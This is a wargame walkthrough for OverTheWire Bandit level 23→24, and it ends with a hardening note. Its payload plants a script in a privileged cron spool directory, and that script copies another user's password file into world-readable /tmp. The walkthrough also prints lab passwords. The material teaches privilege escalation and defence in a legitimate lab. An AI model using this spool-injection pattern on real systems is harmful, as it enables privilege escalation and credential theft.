---
title: "OverTheWire Bandit — Level 23 → 24"
description: "A step by step tutorial for OverTheWire Bandit Level 23 → 24."
pubDate: "2023-05-29"
slug: "overTheWire-Bandit-Level-23-to-24"
category: "Linux"
series: "bandit"
seriesOrder: 24
difficulty: "Beginner"
tags: ["overthewire", "linux", "bash-cli", "permissions", "cron", "ssh"]
officialUrl: "https://overthewire.org/wargames/bandit/bandit24.html"
comments: true
readingTime: 6
---

## Login

Log in as **bandit23** using the password you obtained from Level 22 → 23.

```bash
ssh bandit23@bandit.labs.overthewire.org -p 2220
# password: 0Zf11ioIjMVN551jX3CmStKLYqjk54Ga
```

> Why? Each Bandit level is a separate UNIX user. To solve 23 → 24, you must be the `bandit23` user.

## Task

![Task](/assets/images/bandit/level-23-to-24/task.jpg)

A **cron job** runs as **`bandit24`**. Read its config and script. If it executes files from a writable directory, drop a tiny script there that prints the **password for `bandit24`** to a place you can read.

## Anatomy of the Spool Processor

In Levels 21 and 22, cron jobs passively leaked passwords into `/tmp`. Level 23 → 24 flips the model: `bandit24`'s cron job runs an automated **spool runner** that picks up executable files submitted into a shared directory and executes them directly as `bandit24`.

Here is the lifecycle of a payload once you copy it into `/var/spool/bandit24/foo`:

```text
  bandit23 stages script          /var/spool/bandit24/foo            cron (as bandit24, every 60s)
  ──────────────────────          ───────────────────────            ─────────────────────────────
  mktemp -d (0700)                getpass.sh                         stat --format "%U" ./$i == "bandit23"
  chmod +x getpass.sh  ──cp──▶    (owner=bandit23, +x)   ──tick──▶   timeout -s 9 60 ./getpass.sh
                                                                           │
                                                                           ├──▶ writes /tmp/b24_pass.txt (644)
                                                                           └──▶ rm -f ./getpass.sh
```

Reading the spool script line by line reveals four strict requirements your payload has to satisfy:

1. **Exact directory (`foo`):** The script `cd`s into `/var/spool/bandit24/foo`, not `/var/spool/bandit24`. Putting your script in the parent folder does nothing.
2. **Ownership gate (`stat --format "%U"`):** The check `if [ "${owner}" = "bandit23" ]` ensures only files owned by `bandit23` get executed. Any file created or copied as `bandit23` passes automatically.
3. **Direct execution (`./$i`):** `timeout -s 9 60 ./$i` invokes your file via `execve()`, not `bash ./$i`. That means your file **must** have executable permissions (`chmod +x`) and either a valid shebang (`#!/bin/bash` or `#!/bin/sh`) or be a compiled ELF binary, and it will receive `SIGKILL` (`-s 9`) if it runs longer than 60 seconds.
4. **Cleanup & dotfile globbing (`for i in * .*` / `rm -f ./$i`):** Notice how the loop explicitly expands both `*` and `.*` while skipping `.` and `..` (`if [ "$i" != "." -a "$i" != ".." ]`). Every file in `foo`—even hidden dotfiles—gets deleted right after the loop evaluates it, so stage your script in a temporary directory first and copy (`cp`) it over cleanly.

**Further reading:**

* <a href="https://man7.org/linux/man-pages/man5/crontab.5.html" target="_blank" rel="noopener">`crontab(5)` format</a>
* <a href="https://man7.org/linux/man-pages/man8/cron.8.html" target="_blank" rel="noopener">`cron(8)` format</a>
* <a href="https://en.wikipedia.org/wiki/Shell_script" target="_blank" rel="noopener">Shell scripts (Wikipedia)</a>

## Solution

1. **List cron definitions**

   ```bash
   ls -l /etc/cron.d
   ```

   *Why?* Find the file for this level: **`cronjob_bandit24`**.

   ![cron dir](/assets/images/bandit/level-23-to-24/cron-dir.jpg)

2. **Read the cron file**

   ```bash
   cat /etc/cron.d/cronjob_bandit24
   ```

   You should see it runs **as `bandit24`** and calls `/usr/bin/cronjob_bandit24.sh` every minute.

   ![cron file](/assets/images/bandit/level-23-to-24/cron-file.jpg)

3. **Open the referenced script (note the spool path & owner check)**

   ```bash
   cat /usr/bin/cronjob_bandit24.sh
   ```

   In my run it shows (abridged):

   ```bash
   myname=$(whoami)                     # bandit24
   cd /var/spool/$myname/foo
   for i in * .*; do
     if [ "$i" != "." -a "$i" != ".." ]; then
       owner="$(stat --format "%U" ./$i)"
       if [ "${owner}" = "bandit23" ]; then
         timeout -s 9 60 ./$i
       fi
       rm -f ./$i
     fi
   done
   ```

   *Why?* Payloads must be placed in **`/var/spool/bandit24/foo`** and be **owned by `bandit23`** (which happens automatically when you copy them as `bandit23`). Notice also `rm -f ./$i` runs unconditionally after the `if`, so any syntax error or missing `+x` bit means the file gets deleted without giving you output.

   ![script](/assets/images/bandit/level-23-to-24/script.jpg)

4. **Create a payload that writes the password to `/tmp`**

   ```bash
   WORKDIR=$(mktemp -d)
   cat > "$WORKDIR/getpass.sh" << 'EOF'
   #!/bin/bash
   cat /etc/bandit_pass/bandit24 > /tmp/b24_pass.txt
   chmod 644 /tmp/b24_pass.txt
   EOF
   chmod +x "$WORKDIR/getpass.sh"
   ```

   *Why?* Two details here save headaches:
   * Using single-quoted `'EOF'` prevents your current shell from expanding anything prematurely inside the heredoc.
   * Writing to `/tmp/b24_pass.txt` (instead of `"$WORKDIR/b24_pass.txt"`) is critical! `mktemp -d` creates `$WORKDIR` with mode **`0700`**, so `bandit24` cannot traverse or write inside `$WORKDIR`—redirecting output there would silently fail with `Permission denied`. Explicitly running `chmod 644` ensures `bandit23` can read `/tmp/b24_pass.txt` afterward.

5. **Drop the payload into the spool directory (the `foo` subdir!)**

   ```bash
   SPOOL="/var/spool/bandit24/foo"
   ls -ld "$SPOOL"            # sanity-check
   cp "$WORKDIR/getpass.sh" "$SPOOL/"
   ```

   *Why?* Staging first and copying with `cp` ensures `cron` never catches an incomplete file mid-edit. Within 60 seconds, `cron` picks it up, executes it as `bandit24`, and removes it from `$SPOOL`.

   ![cat](/assets/images/bandit/level-23-to-24/cat.jpg)

6. **Read the password produced by the payload**

   ```bash
   cat /tmp/b24_pass.txt
   ```

   *Why?* Once the minute ticks over, `/tmp/b24_pass.txt` contains the **password for `bandit24`**.

   ![read](/assets/images/bandit/level-23-to-24/pass.jpg)

   *Alternative polling trick:* Instead of manually hitting `cat` repeatedly while waiting for the minute rollover, you can wait cleanly until the file appears:

   ```bash
   while [ ! -s /tmp/b24_pass.txt ]; do sleep 2; done; cat /tmp/b24_pass.txt
   ```

   And if you ever want to clean up after yourself on the shared host, remove your temporary directory (`rm -rf "$WORKDIR"`). Note that `/tmp/b24_pass.txt` will be owned by `bandit24`, so only `bandit24` (or `/tmp` cleanup) can delete it unless you pick a filename inside a `0777` subdir or keep it unique.

7. **Log in to the next level (bandit24)**

   ```bash
   exit
   ssh bandit24@bandit.labs.overthewire.org -p 2220
   # paste the password from /tmp/b24_pass.txt
   ```

## Password

> This is the password shown in my run; copy the one from your terminal if it differs.

```
gb8KRRCsshuZXI0tUuR6ypOFjiZbf3G8
```

**Troubleshooting**

* **Wrong directory** → Use **`/var/spool/bandit24/foo`**, not `/var/spool/bandit24`. `ls -ld "$SPOOL"` should show write/execute access for your group/others.
* **Not executed** → Ensure the file is a **regular file**, has `#!/bin/bash` at line 1, is **executable** (`chmod +x`), and **owner = `bandit23`**.
* **No output / file missing** → Wait up to 60s; cron deletes payloads after running (`rm -f ./$i`). If `/tmp/b24_pass.txt` already existed owned by someone else on the shared server, pick a unique filename like `/tmp/b24_$(id -u)_$$.txt`.
* **Silent `Permission denied` inside payload** → Make sure your payload writes to `/tmp/...`, NOT back inside `$WORKDIR` (`mktemp -d` defaults to `0700`, blocking `bandit24`).
* **Timeout** → The script uses `timeout -s 9 60`. Keep your payload fast and non-interactive.

---

## Copy-paste quick run (one shot)

```bash
# Inspect cron & script
cat /etc/cron.d/cronjob_bandit24
cat /usr/bin/cronjob_bandit24.sh

# Drop payload into the correct spool subdir
SPOOL=/var/spool/bandit24/foo
WORKDIR=$(mktemp -d)
cat > "$WORKDIR/getpass.sh" << 'EOF'
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/b24_pass.txt
chmod 644 /tmp/b24_pass.txt
EOF
chmod +x "$WORKDIR/getpass.sh"
cp "$WORKDIR/getpass.sh" "$SPOOL/"

# After ≤60s:
cat /tmp/b24_pass.txt
```

---

## Hardening Note: Why Spool Execution Runners Are Dangerous

In real infrastructure, periodic scripts that scan a directory and execute arbitrary drop-in files are a textbook **local privilege escalation (LPE)** pattern:

* **Execute data, never user-writable code:** A privileged cron job should parse structured data (JSON, INI, queue messages) from a tightly permissioned directory, never invoke `./$i` on files writable by a lower-privileged user.
* **Unquoted `./$i` & glob expansion:** In `cronjob_bandit24.sh`, `./$i` is unquoted, and `for i in * .*` expands filenames starting with `-` or containing spaces into separate arguments for `timeout` and `rm`. Always quote `"./$i"` and use `--` (`rm -f -- "./$i"`) when iterating untrusted filenames.
* **TOCTOU (Time-of-Check to Time-of-Use) races:** Checking `stat --format "%U" ./$i` and then running `./$i` in a separate step leaves a window between validation and execution where a writable directory allows swapping the file or symlink. Whenever a privileged service processes untrusted paths, restrict directory write permissions (`0750` owned by the service user) rather than filtering files after the fact.

---

**Congrats 🎉** You abused a cron-executed spool to run your own code as the next user — welcome to **bandit24**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
